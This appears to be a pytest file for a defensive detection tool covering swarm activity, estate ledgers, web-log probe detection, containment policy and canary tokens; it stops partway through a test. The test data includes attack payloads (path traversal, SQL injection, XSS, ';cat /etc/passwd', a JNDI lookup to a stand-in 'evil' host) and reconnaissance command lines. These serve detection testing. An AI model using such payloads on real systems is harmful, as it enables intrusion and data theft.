"""Swarm defence: host detectors, estate swarm intelligence, edge probing,
deception, containment mapping, posture, eval scenarios and CLI."""

from __future__ import annotations

import json
import threading
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

from plasma import (
    canary,
    canary_tokens,
    cli,
    edge,
    enforce,
    estate,
    evals_swarm,
    killswitch,
    posture,
    swarm,
    watch,
)


def _now():
    return datetime.now(timezone.utc)


def _ts(seconds_ago=0):
    stamp = _now() - timedelta(seconds=seconds_ago)
    return stamp.isoformat().replace("+00:00", "Z")


def _proc(seconds_ago=0, process="powershell.exe", parent="cmd.exe",
          cmdline="powershell -c whoami", user="CORP\\bob", pid=100,
          host="WS1", **fields):
    row = {"ts": _ts(seconds_ago), "host": host, "kind": "process",
           "process": process, "parent": parent, "user": user, "pid": pid,
           "cmdline": cmdline}
    row.update(fields)
    return row


# ---------------------------------------------------------------------------
# host-level swarm detectors
# ---------------------------------------------------------------------------

def test_swarm_clean_activity_produces_no_findings():
    rows = []
    for index in range(15):
        rows.append(_proc(600 - index * 20, process="notepad.exe",
                          parent="explorer.exe",
                          cmdline="notepad.exe C:\\docs\\note.txt",
                          dest_ip="10.0.0.5", dest_port=445, pid=200 + index))
    assert swarm.scan_rows(rows) == []


def test_swarm_churn_detected_and_repeated_once():
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist", "get-localgroup"]
    rows = [_proc(300 - index * 10, cmdline=f"powershell -Command {command}",
                  pid=100 + index) for index, command in enumerate(commands)]
    findings = swarm.scan_rows(rows)
    churn = [f for f in findings if f["type"] == "swarm_churn"]
    assert len(churn) == 1
    assert churn[0]["distinct_shapes"] == 10
    assert churn[0]["process"] == "powershell.exe"
    assert churn[0]["score"] == 8
    assert "examples" in churn[0]


def test_swarm_churn_below_threshold_is_quiet():
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist"]
    rows = [_proc(300 - index * 10, cmdline=f"powershell -Command {command}")
            for index, command in enumerate(commands)]
    assert [f for f in swarm.scan_rows(rows) if f["type"] == "swarm_churn"] == []


def test_swarm_churn_splits_windows():
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist"]
    rows = [_proc(3600 - index * 10, cmdline=f"powershell -Command {command}")
            for index, command in enumerate(commands)]
    rows += [_proc(600 - index * 10, cmdline=f"powershell -Command {command}")
             for index, command in enumerate(commands)]
    assert [f for f in swarm.scan_rows(rows) if f["type"] == "swarm_churn"] == []


def test_swarm_churn_ignores_plasma_self_and_suppressed():
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist", "get-process"]
    rows = [_proc(300 - index * 10, process="plasma.exe",
                  parent="services.exe",
                  cmdline=f"plasma.exe {command}") for index, command in
            enumerate(commands)]
    rows += [_proc(300 - index * 10, cmdline=f"powershell -Command {command}",
                   suppressed=True) for index, command in enumerate(commands)]
    assert swarm.scan_rows(rows) == []


def test_swarm_churn_ignores_service_hosts():
    # svchost.exe varies its -k/-s command line per service instance.
    rows = [_proc(300 - index * 10, process="svchost.exe", parent="services.exe",
                  cmdline=f"svchost.exe -k netsvcs -p -s Service{index}")
            for index in range(14)]
    assert swarm.scan_rows(rows) == []


def test_swarm_branching_ignores_system_service_parents():
    children = [f"svc{index}.exe" for index in range(14)]
    for parent in ("services.exe", "svchost.exe", "explorer.exe"):
        rows = [_proc(200 - index * 5, process=child, parent=parent,
                      cmdline=child, pid=500 + index)
                for index, child in enumerate(children)]
        assert swarm.scan_rows(rows) == [], parent
    # cmd.exe/powershell.exe still count as orchestration parents.
    rows = [_proc(200 - index * 5, process=child, parent="cmd.exe",
                  cmdline=child, pid=500 + index)
            for index, child in enumerate(children)]
    assert [f["type"] for f in swarm.scan_rows(rows)] == ["swarm_branching"]


def test_swarm_fanout_detected():
    rows = [_proc(300 - index * 5, process="python.exe", pid=400,
                  cmdline="python.exe probe.py", dest_ip=f"10.0.0.{index + 1}",
                  dest_port=445) for index in range(15)]
    findings = [f for f in swarm.scan_rows(rows) if f["type"] == "swarm_fanout"]
    assert findings and findings[0]["distinct_dests"] == 15
    assert len(findings[0]["dests"]) == 5


def test_swarm_fanout_below_threshold_is_quiet():
    rows = [_proc(300 - index * 5, process="python.exe",
                  dest_ip=f"10.0.0.{index + 1}", dest_port=445)
            for index in range(14)]
    assert [f for f in swarm.scan_rows(rows) if f["type"] == "swarm_fanout"] == []


def test_swarm_scan_requires_ports_and_destinations():
    rows = [_proc(200 - index * 5, process="masscan.exe",
                  dest_ip=f"10.0.1.{1 + index % 4}", dest_port=1000 + index)
            for index in range(12)]
    findings = [f for f in swarm.scan_rows(rows) if f["type"] == "swarm_scan"]
    assert findings and findings[0]["distinct_ports"] == 12
    assert findings[0]["distinct_dests"] == 4
    # Same ports across one destination is not a scan.
    single = [_proc(200 - index * 5, process="masscan.exe", dest_ip="10.0.1.1",
                    dest_port=1000 + index) for index in range(12)]
    assert [f for f in swarm.scan_rows(single) if f["type"] == "swarm_scan"] == []


def test_swarm_branching_detected():
    children = ["whoami.exe", "ipconfig.exe", "net.exe", "nltest.exe",
                "curl.exe", "certutil.exe", "powershell.exe", "wmic.exe",
                "reg.exe", "sc.exe", "schtasks.exe", "findstr.exe"]
    rows = [_proc(200 - index * 5, process=child, parent="cmd.exe",
                  cmdline=f"{child} /?", pid=500 + index)
            for index, child in enumerate(children)]
    findings = [f for f in swarm.scan_rows(rows) if f["type"] == "swarm_branching"]
    assert findings and findings[0]["distinct_children"] == 12
    assert findings[0]["score"] == 7


def test_swarm_local_spray_detected():
    users = ["alice", "bob", "carol", "dave", "erin", "frank"]
    rows = [{"ts": _ts(600 - index * 30), "host": "WS1", "kind": "auth",
             "event_id": 4625, "user": f"CORP\\{users[index % 6]}",
             "dest_ip": "198.51.100.9", "description": "logon fail"}
            for index in range(9)]
    findings = [f for f in swarm.scan_rows(rows)
                if f["type"] == "swarm_spray_local"]
    assert findings and findings[0]["distinct_users"] == 6
    assert findings[0]["source"] == "198.51.100.9"
    assert findings[0]["score"] == 8


def test_swarm_spray_ignores_single_account_and_machine_accounts():
    rows = [{"ts": _ts(600 - index * 30), "host": "WS1", "kind": "auth",
             "event_id": 4625, "user": "CORP\\alice",
             "dest_ip": "198.51.100.9"} for index in range(12)]
    assert [f for f in swarm.scan_rows(rows)
            if f["type"] == "swarm_spray_local"] == []
    rows = [{"ts": _ts(600 - index * 30), "host": "WS1", "kind": "auth",
             "event_id": 4625, "user": f"WS{index}$",
             "dest_ip": "198.51.100.9"} for index in range(9)]
    assert [f for f in swarm.scan_rows(rows)
            if f["type"] == "swarm_spray_local"] == []


def test_swarm_scan_rows_tolerates_malformed_rows():
    rows = [None, "x", {"ts": "not-a-time", "process": "a"},
            {"ts": _ts(5), "kind": "process"}]
    assert swarm.scan_rows(rows) == []


def test_swarm_scan_store_returns_counts(tmp_path):
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist", "get-localgroup"]
    rows = [_proc(300 - index * 10, cmdline=f"powershell -Command {command}")
            for index, command in enumerate(commands)]
    path = tmp_path / "events.jsonl"
    path.write_text("".join(json.dumps(row) + "\n" for row in rows))
    res = swarm.scan_store(path)
    assert res["ok"] is True and res["scanned_rows"] == 10
    assert res["counts"].get("swarm_churn") == 1
    assert res["top_score"] == 8


# ---------------------------------------------------------------------------
# estate-level swarm intelligence
# ---------------------------------------------------------------------------

def _bucket_keys(count=12):
    now = _now()
    bucket_s = swarm.ACTIVITY_BUCKET_MINUTES * 60
    last = int(now.timestamp()) // bucket_s
    return [str(last - offset) for offset in range(count - 1, -1, -1)]


def test_estate_findings_burst_and_flat():
    keys = _bucket_keys(12)
    rows = {key: 1 for key in keys}
    rows[keys[-1]] = 150
    estate_doc = {"activity": {"bucket_minutes": 5, "rows": rows,
                               "hosts": {keys[-1]: 2},
                               "top": {keys[-1]: [["WS1", 100], ["WS2", 50]]}}}
    found = swarm.estate_findings(estate_doc)
    burst = [f for f in found if f["type"] == "estate_swarm_burst"]
    assert burst and burst[0]["rows"] == 150
    assert burst[0]["bucket_start"] and burst[0]["hosts"] == 2
    flat = {"activity": {"rows": {key: 5 for key in keys}}}
    assert swarm.estate_findings(flat) == []


def test_estate_findings_breadth():
    keys = _bucket_keys(12)
    estate_doc = {"activity": {
        "rows": {key: 10 for key in keys},
        "bursts": {"WS1": [keys[-1]], "WS2": [keys[-1]], "WS3": [keys[-2]]},
    }}
    found = swarm.estate_findings(estate_doc)
    breadth = [f for f in found if f["type"] == "estate_swarm_breadth"]
    assert len(breadth) == 1 and breadth[0]["host_count"] == 2
    assert breadth[0]["hosts"] == ["WS1", "WS2"]


def test_estate_findings_spray_swarm_and_slow():
    keys = _bucket_keys(3)
    estate_doc = {
        "activity": {"rows": {key: 1 for key in keys}},
        "failures": {
            "count": 9,
            "by_source": {
                "203.0.113.50": {"count": 9, "hosts": ["WS1", "WS2"],
                                 "users": ["alice", "bob", "carol", "dave",
                                           "erin"]},
                "198.51.100.1": {"count": 2, "hosts": ["WS1"], "users": ["x"]},
            },
            "by_user": {
                "alice": {"WS1": 2, "WS2": 1, "WS3": 2},
                "bob": {"WS1": 1},
            },
        },
    }
    found = swarm.estate_findings(estate_doc)
    types = {f["type"]: f for f in found}
    assert types["estate_spray_swarm"]["score"] == 9
    assert types["estate_spray_swarm"]["source"] == "203.0.113.50"
    assert types["estate_spray_slow"]["user"] == "alice"
    assert "bob" not in {f["key"] for f in found}


def test_estate_findings_edge_fanout():
    estate_doc = {"edge": {"requests": 100, "errors": 60, "sources": {
        "203.0.113.9": {"count": 40, "hosts": ["edge1", "edge2", "edge3"]},
        "203.0.113.10": {"count": 40, "hosts": ["edge1"]},
    }}}
    found = [f for f in swarm.estate_findings(estate_doc)
             if f["type"] == "estate_edge_fanout"]
    assert len(found) == 1 and found[0]["source"] == "203.0.113.9"
    assert found[0]["host_count"] == 3


def test_estate_findings_tolerates_malformed():
    for doc in ({}, {"activity": "x"}, {"activity": {"rows": []}},
                {"failures": {"by_source": {"s": "x"}}},
                {"edge": {"sources": {"s": 5}}},
                {"activity": {"bursts": {"h": "x"}}}):
        assert swarm.estate_findings(doc) == []


def test_indicators_extract_and_ignore_low_scores():
    findings = [
        {"type": "estate_spray_swarm", "score": 9, "source": "203.0.113.50",
         "hosts": ["WS1", "WS2"], "detail": "spray"},
        {"type": "estate_hash_fanout", "score": 8, "hash": "ab" * 32,
         "hosts": ["WS1", "WS2"]},
        {"type": "estate_user_fanout", "score": 9, "user": "alice",
         "linked": True, "hosts": ["WS1", "WS2"]},
        {"type": "estate_user_fanout", "score": 7, "user": "bob",
         "linked": False, "hosts": ["WS1"]},
        {"type": "canary_tripped", "score": 10, "host": "WS2"},
        {"type": "chain_phish_spawn_chain", "score": 5, "user": "carol"},
        {"type": "edge_swarm_login", "score": 9, "src_ip": "198.51.100.8"},
    ]
    ind = swarm.indicators(findings)
    assert [item["value"] for item in ind["sources"]] == sorted(
        ["203.0.113.50", "198.51.100.8"], reverse=True) or \
        {"203.0.113.50", "198.51.100.8"} == {i["value"] for i in ind["sources"]}
    assert ind["hashes"][0]["value"] == "ab" * 32
    assert [u["value"] for u in ind["users"]] == ["alice"]
    assert [h["value"] for h in ind["hosts"]] == ["WS2"]
    assert ind["suggested_actions"]["sources"] == ["block_ip"]
    assert ind["count"] == 5


# ---------------------------------------------------------------------------
# estate ledger build / merge with swarm blocks
# ---------------------------------------------------------------------------

def test_estate_build_activity_failures_and_edge(tmp_path):
    rows = []
    for index in range(5):
        rows.append({"ts": _ts(index * 60), "host": "WS1", "kind": "auth",
                     "event_id": 4625, "user": f"CORP\\u{index}",
                     "dest_ip": "203.0.113.50", "process": "cmd.exe"})
    rows.append({"ts": _ts(30), "host": "edge1", "kind": "http",
                 "src_ip": "198.51.100.7", "path": "/login", "status": 401,
                 "method": "POST"})
    rows.append({"ts": _ts(20), "host": "edge1", "kind": "http",
                 "src_ip": "198.51.100.7", "path": "/home", "status": 200,
                 "method": "GET"})
    path = tmp_path / "events.jsonl"
    path.write_text("".join(json.dumps(row) + "\n" for row in rows))
    ledger = estate.build(path, host="WS1", window_minutes=60)
    assert estate.verify_ledger(ledger)["ok"] is True
    activity = ledger["activity"]
    assert activity["bucket_minutes"] == 5
    assert len(activity["rows"]) >= 12          # zeros included
    assert sum(activity["rows"].values()) >= 7
    assert sum(activity["identity_failures"].values()) >= 5
    failures = ledger["failures"]
    assert failures["count"] >= 5
    assert failures["by_user"].get("u0") == 1
    assert failures["by_source"]["203.0.113.50"]["count"] == 5
    assert "u0" in failures["by_source"]["203.0.113.50"]["users"]
    assert ledger["edge"]["requests"] == 2
    assert ledger["edge"]["errors"] == 1
    assert ledger["edge"]["sources"]["198.51.100.7"] == 1


def test_estate_merge_sums_activity_and_unions_failures():
    keys = _bucket_keys(4)
    def host_ledger(host, burst, users):
        body = {
            "schema": estate.SCHEMA, "kind": "host-edge-ledger",
            "host": host, "role": "member", "generated_at": _ts(0),
            "window": {"minutes": 60}, "n": 10, "users": {},
            "processes": {}, "hashes": {}, "truncated": {},
            "coverage": {},
            "activity": {"bucket_minutes": 5,
                         "rows": {key: (burst if key == keys[-1] else 0)
                                  for key in keys},
                         "identity_failures": {key: 0 for key in keys}},
            "failures": {
                "count": users,
                "by_user": {"alice": 1},
                "by_source": {"203.0.113.50": {
                    "count": users, "users": {f"u{i}": 1 for i in range(users)}}},
            },
            "edge": {"requests": 10, "errors": 5,
                     "sources": {"198.51.100.7": 5}},
        }
        return estate.sign_ledger(body)

    merged = estate.merge([host_ledger("WS1", 100, 4),
                           host_ledger("WS2", 80, 3)])
    assert merged["activity"]["rows"][keys[-1]] == 180
    assert merged["activity"]["hosts"][keys[-1]] == 2
    assert len(merged["activity"]["top"][keys[-1]]) == 2
    assert "WS1" in merged["activity"]["bursts"]
    assert "WS2" in merged["activity"]["bursts"]
    source = merged["failures"]["by_source"]["203.0.113.50"]
    assert source["count"] == 7
    assert sorted(source["hosts"]) == ["WS1", "WS2"]
    assert len(source["users"]) == 4
    assert merged["failures"]["by_user"]["alice"] == {"WS1": 1, "WS2": 1}
    assert sorted(merged["edge"]["sources"]["198.51.100.7"]["hosts"]) == [
        "WS1", "WS2"]
    assert estate.verify_ledger(merged)["ok"] is True


def test_estate_merge_old_ledger_without_swarm_blocks_still_merges():
    old = estate.sign_ledger({
        "schema": estate.SCHEMA, "kind": "host-edge-ledger", "host": "OLD",
        "role": "member", "generated_at": _ts(0),
        "window": {"minutes": 60}, "n": 1, "users": {}, "processes": {},
        "hashes": {}, "truncated": {}, "coverage": {},
    })
    merged = estate.merge([old])
    assert merged["activity"]["rows"] == {}
    assert merged["failures"]["by_source"] == {}
    assert merged["edge"]["sources"] == {}
    assert estate.findings(merged)["ok"] is True


def test_estate_merge_keeps_zero_buckets_so_single_bucket_burst_is_seen():
    keys = _bucket_keys(12)
    ledgers = []
    for host, burst in (("H2", 160), ("H3", 100)):
        body = {
            "schema": estate.SCHEMA, "kind": "host-edge-ledger", "host": host,
            "role": "member", "generated_at": _ts(0),
            "window": {"minutes": 60}, "n": burst, "users": {},
            "processes": {}, "hashes": {}, "truncated": {}, "coverage": {},
            "activity": {"bucket_minutes": 5,
                         "rows": {key: (burst if key == keys[-1] else 0)
                                  for key in keys},
                         "identity_failures": {key: 0 for key in keys}},
        }
        ledgers.append(estate.sign_ledger(body))
    merged = estate.merge(ledgers)
    assert len(merged["activity"]["rows"]) == 12
    assert merged["activity"]["rows"][keys[0]] == 0
    assert merged["activity"]["rows"][keys[-1]] == 260
    found = {f["type"] for f in swarm.estate_findings(merged)}
    assert "estate_swarm_burst" in found and "estate_swarm_breadth" in found


def test_estate_findings_report_includes_indicators():
    keys = _bucket_keys(12)
    body = {
        "schema": estate.SCHEMA, "kind": "estate-edge-ledger",
        "generated_at": _ts(0), "window_minutes": 60, "hosts": {},
        "users": {}, "processes": {}, "hashes": {}, "hash_hosts": {},
        "truncated": {}, "activity": {"bucket_minutes": 5, "rows": {
            **{key: 1 for key in keys}, keys[-1]: 150}},
        "failures": {"count": 0, "by_source": {}, "by_user": {}},
        "edge": {"requests": 0, "errors": 0, "sources": {}},
    }
    estate.sign_ledger(body)
    report = estate.findings(body)
    assert any(f["type"] == "estate_swarm_burst" for f in report["findings"])
    assert "indicators" in report and "suggested_actions" in report["indicators"]


def test_estate_sync_writes_indicators_json(tmp_path):
    entries = []
    for index, host in enumerate(["WS1", "WS2"]):
        path = tmp_path / f"{host}.jsonl"
        rows = []
        for offset in range(120 if host == "WS1" else 60):
            rows.append({"ts": _ts(60), "host": host, "kind": "process",
                         "process": "cmd.exe", "parent": "explorer.exe"})
        rows.append({"ts": _ts(60), "host": host, "kind": "auth",
                     "event_id": 4625, "user": f"CORP\\u{index}",
                     "dest_ip": "203.0.113.50"})
        rows.append({"ts": _ts(60), "host": host, "kind": "auth",
                     "event_id": 4625, "user": "CORP\\alice",
                     "dest_ip": "203.0.113.50"})
        path.write_text("".join(json.dumps(row) + "\n" for row in rows))
        entries.append({"name": host, "transport": "file",
                        "events_path": str(path)})
    inventory = tmp_path / "inventory.json"
    inventory.write_text(json.dumps({"hosts": entries}))
    out = tmp_path / "estate"
    result = estate.sync(inventory, out, threshold=2)
    assert result["ok"] is True
    assert (out / "indicators.json").exists()
    indicators = json.loads((out / "indicators.json").read_text())
    assert indicators["suggested_actions"]["sources"] == ["block_ip"]
    assert "203.0.113.50" in [s["value"] for s in indicators["sources"]]
    assert result["indicators_path"].endswith("indicators.json")


def test_estate_build_trim_keeps_signature(tmp_path, monkeypatch):
    rows = [{"ts": _ts(30), "host": "WS1", "kind": "process",
             "process": "cmd.exe", "parent": "explorer.exe",
             "user": "CORP\\bob",
             "file_hash": f"{index:064x}"} for index in range(10)]
    path = tmp_path / "events.jsonl"
    path.write_text("".join(json.dumps(row) + "\n" for row in rows))
    monkeypatch.setattr(estate, "MAX_LEDGER_BYTES", 1500)
    ledger = estate.build(path, host="WS1", window_minutes=60)
    assert estate.verify_ledger(ledger)["ok"] is True
    assert ledger["hashes"] == {}
    assert "size_after_trim" in ledger
    assert len(ledger["activity"]["rows"]) <= 24


# ---------------------------------------------------------------------------
# edge: parsing, ingest, detectors
# ---------------------------------------------------------------------------

def test_edge_parse_combined_common_and_numeric_month():
    line = ('198.51.100.7 - - [10/Oct/2026:13:55:36 -0700] '
            '"GET /a HTTP/1.1" 404 10 "-" "curl/8"')
    row = edge.parse_line(line, host="edge1")
    assert row["ts"] == "2026-10-10T20:55:36Z"
    assert row["src_ip"] == "198.51.100.7" and row["method"] == "GET"
    assert row["path"] == "/a" and row["status"] == 404
    assert row["user_agent"] == "curl/8" and row["kind"] == "http"
    assert row["source"] == "edge"
    numeric = edge.parse_line(
        '198.51.100.7 - - [10/10/2026:13:55:37 -0700] "GET /b HTTP/1.1" 200 10')
    assert numeric["status"] == 200 and numeric["user_agent"] is None
    assert edge.parse_line("garbage line") is None
    assert edge.parse_line("") is None


def test_edge_parse_json_aliases():
    data = {"@timestamp": "2026-12-30T10:00:00Z", "client_ip": "203.0.113.7",
            "request": "POST /login HTTP/1.1", "status_code": 401,
            "username": "alice", "http_user_agent": "python-requests/2",
            "vhost": "portal.example"}
    row = edge.parse_line(json.dumps(data), host="edge2")
    assert row["src_ip"] == "203.0.113.7"
    assert row["method"] == "POST" and row["path"] == "/login"
    assert row["status"] == 401 and row["user"] == "alice"
    assert row["dest_host"] == "portal.example"
    # explicit json format refuses a non-JSON line
    assert edge.parse_line('1.2.3.4 - - [x] "GET / HTTP/1.1" 200 1',
                           fmt="json") is None


def test_edge_ingest_writes_dedupes_and_bounds(tmp_path):
    log = tmp_path / "access.log"
    lines = [
        '198.51.100.7 - - [10/Oct/2026:13:55:36 -0700] "GET /a HTTP/1.1" 404 10 "-" "curl/8"',
        '{"ts":"2026-10-10T20:55:38Z","src_ip":"198.51.100.8","method":"POST","path":"/login","status":401,"user":"alice"}',
        "not a log line",
    ]
    log.write_text("\n".join(lines) + "\n")
    store = tmp_path / "events.jsonl"
    first = edge.ingest_log(log, store, host="edge1")
    assert first["ok"] and first["read"] == 3 and first["parsed"] == 2
    assert first["written"] == 2 and first["skipped"] == 1
    second = edge.ingest_log(log, store, host="edge1")
    assert second["written"] == 0 and second["duplicates"] == 2
    limited = edge.ingest_log(log, tmp_path / "e2.jsonl", max_lines=2)
    assert limited["read"] == 2 and limited["parsed"] == 1
    assert limited["skipped"] == 1
    rows = [json.loads(line) for line in store.read_text().splitlines()]
    assert all(row["kind"] == "http" for row in rows)


def test_edge_probe_clean_rows_are_quiet():
    base = _now()
    rows = []
    for index in range(40):
        rows.append({"ts": (base - timedelta(seconds=60 - index)).isoformat(),
                     "src_ip": "203.0.113.5", "path": "/api/items",
                     "method": "GET", "status": 200})
    assert edge.probe_findings(rows) == []


def test_edge_probe_enum():
    base = _now()
    rows = []
    for index in range(30):
        rows.append({"ts": (base - timedelta(seconds=300 - index * 5)).isoformat(),
                     "src_ip": "198.51.100.7", "path": f"/admin/p{index}",
                     "method": "GET", "status": 404,
                     "user_agent": "ffuf/2"})
    found = edge.probe_findings(rows)
    enum = [f for f in found if f["type"] == "edge_swarm_enum"]
    assert enum and enum[0]["distinct_paths"] == 30
    assert enum[0]["user_agent"] == "ffuf/2" and enum[0]["score"] == 8
    # 29 distinct paths is under the floor
    short = rows[:29]
    assert [f for f in edge.probe_findings(short)
            if f["type"] == "edge_swarm_enum"] == []


def test_edge_probe_login():
    base = _now()
    rows = []
    for index in range(10):
        rows.append({"ts": (base - timedelta(seconds=200 - index * 10)).isoformat(),
                     "src_ip": "198.51.100.8", "path": "/login",
                     "method": "POST", "status": 401,
                     "user": f"acct{index % 5}"})
    found = edge.probe_findings(rows)
    login = [f for f in found if f["type"] == "edge_swarm_login"]
    assert login and login[0]["failures"] == 10
    assert login[0]["distinct_users"] == 5 and login[0]["score"] == 9
    assert [f for f in edge.probe_findings(rows[:9])
            if f["type"] == "edge_swarm_login"] == []


def test_edge_probe_exploit():
    base = _now()
    paths = ["/../../etc/passwd", "/?id=1 union select 1",
             "/x?q=<script>alert(1)</script>", "/run?c=;cat /etc/passwd",
             "/a?x=${jndi:ldap://evil}"]
    rows = [{"ts": (base - timedelta(seconds=100 - index * 10)).isoformat(),
             "src_ip": "198.51.100.9", "path": path, "method": "GET",
             "status": 500} for index, path in enumerate(paths)]
    found = edge.probe_findings(rows)
    exploit = [f for f in found if f["type"] == "edge_exploit_probe"]
    assert exploit and exploit[0]["hits"] == 5
    assert {"traversal", "sqli", "xss", "cmdi", "jndi"} <= set(
        exploit[0]["patterns"])
    assert len(exploit[0]["examples"]) == 3
    # a single payload request is not a probe burst
    assert [f for f in edge.probe_findings(rows[:1])
            if f["type"] == "edge_exploit_probe"] == []


def test_edge_probe_distributed():
    base = _now()
    rows = []
    for index in range(12):
        for attempt in range(3):
            rows.append({"ts": (base - timedelta(seconds=60 - index)).isoformat(),
                         "src_ip": f"192.0.2.{index + 1}",
                         "path": "/probe", "method": "GET", "status": 403})
    found = edge.probe_findings(rows)
    distributed = [f for f in found if f["type"] == "edge_swarm_distributed"]
    assert distributed and distributed[0]["sources"] == 12
    assert distributed[0]["errors"] == 36


def test_edge_scan_store_filters_http_rows(tmp_path):
    base = _now()
    rows = [{"ts": (base - timedelta(seconds=100 - index * 2)).isoformat(),
             "host": "edge1", "kind": "http", "src_ip": "198.51.100.7",
             "path": f"/p{index}", "method": "GET", "status": 404}
            for index in range(30)]
    rows.append({"ts": (base - timedelta(seconds=10)).isoformat(),
                 "host": "edge1", "kind": "process", "process": "cmd.exe"})
    path = tmp_path / "events.jsonl"
    path.write_text("".join(json.dumps(row) + "\n" for row in rows))
    res = edge.scan_store(path)
    assert res["http_rows"] == 30 and res["scanned_rows"] == 31
    assert res["counts"].get("edge_swarm_enum") == 1


# ---------------------------------------------------------------------------
# watch integration
# ---------------------------------------------------------------------------

def test_watch_swarm_findings_dedupe_and_new_burst(tmp_path):
    store = tmp_path / "data" / "events.jsonl"
    store.parent.mkdir(parents=True)
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist", "get-localgroup"]
    rows = [_proc(300 - index * 10, cmdline=f"powershell -Command {command}")
            for index, command in enumerate(commands)]
    store.write_text("".join(json.dumps(row) + "\n" for row in rows))
    first = watch._swarm_findings(tmp_path)
    first_types = [f["type"] for f in first]
    assert "swarm_churn" in first_types
    churn = next(f for f in first if f["type"] == "swarm_churn")
    assert churn["process"] == "powershell.exe"
    assert watch._swarm_findings(tmp_path) == []
    assert (tmp_path / watch.SWARM_STATE_FILE).exists()
    assert (tmp_path / watch.SWARM_WINDOW_FILE).exists()
    # A later burst at a new time re-fires.
    later = [_proc(30 - index, cmdline=f"powershell -Command {command}")
             for index, command in enumerate(commands)]
    store.write_text("".join(json.dumps(row) + "\n" for row in later))
    again = watch._swarm_findings(tmp_path)
    assert "swarm_churn" in [f["type"] for f in again]


def test_watch_sweep_surfaces_swarm_finding(tmp_path, monkeypatch):
    from plasma import health
    (tmp_path / "config.json").write_text(json.dumps({
        "events_path": str(tmp_path / "data" / "events.jsonl"),
        "degraded": True, "sensors": {"whids": {"status": "skipped"}}}))
    monkeypatch.setattr(health, "verdict",
                        lambda r: {"status": "ok", "failed": [], "checks": []})
    monkeypatch.setattr(watch.observatory, "run_question",
                        lambda q, **k: {"question": q, "blind_count": 0})
    monkeypatch.setattr("plasma.drift.load", lambda root, name: None)
    store = tmp_path / "data" / "events.jsonl"
    store.parent.mkdir(parents=True)
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist", "get-localgroup"]
    rows = [_proc(300 - index * 10, cmdline=f"powershell -Command {command}")
            for index, command in enumerate(commands)]
    store.write_text("".join(json.dumps(row) + "\n" for row in rows))
    res = watch.sweep(tmp_path)
    swarm_findings = [f for f in res["findings"]
                      if f["type"] == "swarm_churn"]
    assert swarm_findings and swarm_findings[0]["score"] == 8
    assert res["verdict"] == "act now"


# ---------------------------------------------------------------------------
# containment mapping (enforce)
# ---------------------------------------------------------------------------

def test_enforce_edge_login_auto_blocks_and_score_gate():
    policy = enforce.load_policy("__missing__")
    findings = [
        {"type": "edge_swarm_login", "score": 9, "src_ip": "198.51.100.8",
         "detail": "login burst"},
        {"type": "edge_exploit_probe", "score": 8, "src_ip": "198.51.100.9"},
        {"type": "estate_spray_swarm", "score": 9, "source": "203.0.113.50"},
        {"type": "swarm_churn", "score": 8, "pid": 1234,
         "process": "powershell.exe"},
        {"type": "swarm_churn", "score": 8, "detail": "no pid"},
    ]
    proposed = enforce.proposals(findings, policy)
    by_type = {item["type"]: item for item in proposed}
    login = by_type["edge_swarm_login"]
    assert login["action"] == "block_ip" and login["target"] == "198.51.100.8"
    assert login["mode"] == "auto" and login["eligible"] is True
    assert any("auto-approve" in r for r in login["reasons"])
    # score 8 is below the default min_score 9 → denied despite the rule
    assert by_type["edge_exploit_probe"]["mode"] == "denied"
    assert by_type["swarm_churn"]["action"] == "kill_process"
    assert by_type["swarm_churn"]["mode"] == "denied"
    spray = by_type["estate_spray_swarm"]
    assert spray["action"] == "block_ip" and spray["mode"] == "auto"
    assert len(proposed) == 4          # the pid-less churn yields no action


def test_enforce_swarm_kill_allowed_when_policy_lowers_score():
    policy = enforce.load_policy("__missing__")
    policy["min_score"] = 8
    out = enforce.proposals(
        [{"type": "swarm_scan", "score": 8, "pid": 4321,
          "process": "masscan.exe"}], policy)
    assert out[0]["action"] == "kill_process" and out[0]["target"] == "4321"
    assert out[0]["mode"] == "auto"


def test_enforce_policy_parses_auto_approve_findings(tmp_path):
    (tmp_path / "config.json").write_text(json.dumps({"enforcement": {
        "auto_approve_findings": [
            {"finding": "edge_*", "action": "block_ip"},
            {"finding": "swarm_x", "action": "kill_process"},
            "junk", {"finding": "", "action": "x"}]}}))
    policy = enforce.load_policy(tmp_path)
    assert policy["auto_approve_findings"] == [
        {"finding": "edge_*", "action": "block_ip"},
        {"finding": "swarm_x", "action": "kill_process"}]
    out = enforce.proposals(
        [{"type": "edge_swarm_enum", "score": 9, "src_ip": "203.0.113.9"}],
        policy)
    assert out[0]["mode"] == "auto" and out[0]["action"] == "block_ip"


# ---------------------------------------------------------------------------
# deception: credential canary
# ---------------------------------------------------------------------------

def test_credential_canary_creates_http_token_and_file(tmp_path):
    token = canary_tokens.create(tmp_path, "credential",
                                 base_url="http://collector:8088", name=".env")
    assert token["kind"] == "http" and token["category"] == "credential"
    artifact = tmp_path / "canary-artifacts" / ".env"
    assert artifact.exists()
    body = artifact.read_text()
    assert f"API_BASE_URL=http://collector:8088/t/{token['id']}" in body
    assert token["id"] in body
    assert token["id"] in [t["id"] for t in canary_tokens.http_tokens(tmp_path)]
    status = canary_tokens.status(tmp_path)
    assert status["tokens"] == 1 and status["by_kind"] == {"http": 1}
    try:
        canary_tokens.create(tmp_path, "bogus", base_url="http://c:1")
    except ValueError:
        pass
    else:
        raise AssertionError("unknown kind must raise")


def test_credential_canary_hit_is_collected(tmp_path):
    token = canary_tokens.create(tmp_path, "credential",
                                 base_url="http://127.0.0.1:8088")
    server, info = canary_tokens.make_server(
        tmp_path, "127.0.0.1", 0, max_requests=1)
    assert server is not None
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
